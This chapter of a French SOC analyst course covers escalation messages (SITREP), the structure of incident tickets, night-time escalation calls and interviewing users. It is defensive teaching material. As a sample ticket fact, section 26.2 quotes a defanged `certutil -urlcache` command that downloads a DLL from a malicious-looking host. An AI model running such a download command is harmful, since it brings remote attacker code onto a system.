---
title: Chapitre 26 — Communication, escalade et rédaction du ticket SOC
source: Cyber/06 Détection & réponse/Détection & SOC/Analyste SOC.md
note: Analyste SOC
up:
- - Analyste SOC
  - ../index.md
- - Partie V — Réponse opérationnelle
  - index.md
---

## 26.1 Le situation report (SITREP)

Escalader, c'est transférer une décision à quelqu'un qui n'a pas vu ce que vous avez vu. Le message doit donc lui permettre de décider **sans rien demander**. Le format qui a fait ses preuves tient en six lignes, toujours dans le même ordre : quoi, quand, qui, ce qui est fait, ce qui reste à faire, et ce que l'on ne sait pas encore.

| Ligne | Exemple du fil rouge |
|---|---|
| **Quoi** | Compromission confirmée de WKS-PROD-112, étendue à WKS-IT-045. Kerberoasting visant `svc-scada`. |
| **Quand** | Entrée samedi 08:12, mouvement samedi 22:30, vol d'identifiants dimanche 06:15, détection lundi 07:42 (UTC). |
| **Qui** | Compte `marc.dubois`. `svc-scada` à considérer comme compromis. |
| **Fait** | Deux postes isolés, C2 bloqué, compte de Marc désactivé. |
| **À faire** | Changer `svc-scada`, contrôler les accès industriels, collecter les preuves, prévenir le RSSI. |
| **Inconnu** | Le mot de passe de `svc-scada` a-t-il été cassé ? Le réseau industriel a-t-il été touché ? |

La ligne **Inconnu** est la plus utile, et la plus souvent absente. On craint qu'elle fasse mauvais effet, comme un aveu d'incompétence. C'est l'inverse : elle dit au décideur sur quoi porte le risque qu'il prend, et elle oriente la suite de l'enquête. Une escalade sans inconnue est soit très simple, soit incomplète.

## 26.2 Le ticket SOC : un livrable professionnel

Un ticket SOC bien rédigé est la trace de l'investigation. Il doit être compréhensible par un collègue qui ne connaît pas le contexte, reproductible (un autre analyste peut refaire les mêmes requêtes), et factuel (faits horodatés, pas de spéculation non qualifiée).

Il suit une structure stable, pour que le lecteur sache où regarder :

| Partie | Contenu |
|---|---|
| **Résumé** | Deux phrases : verdict, machine, compte |
| **Contexte** | Règle, sévérité, rôle de la machine et de la personne |
| **Faits** | Heure UTC, source, événement, **requête utilisée** |
| **Analyse** | Hypothèses testées, y compris les écartées |
| **Actions** | Qui, quoi, quand, résultat |
| **Suite** | Reste à faire, responsable, délai |
| **Verdict** | VP, BTP, FP ou indéterminé, avec la raison |

Dans la partie « Faits », chaque ligne doit pouvoir être vérifiée. Par exemple : « 07:42:15 UTC — Sysmon, événement 1 — `certutil.exe` (PID 9215), parent `cmd.exe` (9201), parent `WINWORD.EXE` (8412), ligne de commande : `certutil -urlcache -split -f hxxps://update-norexia[.]xyz/lib.dll` ». L'heure, la source, le fait, sans commentaire.

L'interprétation vient dans la partie « Analyse », et seulement là : « L'utilisateur a ouvert un document Word piégé, dont la macro a déclenché un téléchargement par `certutil`. Le fichier obtenu est un outil d'accès à distance inconnu de VirusTotal, qui communique en HTTPS avec un serveur externe. » On y écrit aussi les hypothèses **écartées**, et pourquoi : elles évitent au suivant de refaire le même chemin.

Un bon ticket se lit comme un rapport d'investigation condensé — pas comme une liste de copier-coller de logs sans contexte.

La différence se joue souvent sur une phrase :

| À éviter | À écrire |
|---|---|
| « RAS, faux positif » | « BTP : script de déploiement lancé par l'outil interne, confirmé par l'équipe postes à 09:14 » |
| « Le poste est sain » | « Aucune exécution ni connexion retrouvée entre 07:00 et 12:00 UTC dans Sysmon et le proxy » |
| Quarante lignes de journal brut | Trois lignes utiles, et la requête pour retrouver le reste |

La colonne de droite n'est pas beaucoup plus longue. Elle dit simplement d'où vient la conclusion, et jusqu'où elle va.

## 26.3 Appeler la nuit

La nuit, la personne qui décroche dormait trente secondes plus tôt. Elle ne retiendra ni le nom de la règle, ni l'historique. Il lui faut un fait, un geste, une décision à prendre :

> « Bonsoir, *nom*, SOC. J'ai un incident **critique** sur *système*. **Ce que je vois** : *un fait*. **Ce que j'ai fait** : *un geste*. **Ce dont j'ai besoin** : *une décision*, avant *heure*. »

On demande **une décision à la fois**, on dit clairement ce que l'on ne sait pas, et l'on confirme par écrit juste après l'appel. Cette trace protège tout le monde : celui qui a appelé, et celui qui a répondu à moitié endormi.

## 26.4 Parler à un utilisateur

L'utilisateur est souvent le meilleur témoin de l'enquête. Il sait ce qu'il faisait à 10 h 15, ce que la page a affiché, et si le message lui a paru étrange. Mais il a peur, et la façon de poser la question décide de ce qu'il racontera :

| À éviter | Préférer |
|---|---|
| « Vous avez téléchargé un virus » | « Un fichier de votre poste nous inquiète, j'ai besoin de votre aide » |
| « Qu'avez-vous fait ? » | « Que s'est-il passé juste avant 10 h 15 ? » |
| « Avez-vous donné votre mot de passe ? » | « La page vous a-t-elle demandé de vous connecter ? » |

La seconde colonne obtient de meilleures réponses. Une personne qui craint d'être punie cache la moitié de l'histoire. L'objectif n'est pas de ménager les susceptibilités, mais d'obtenir la vérité, vite.

---
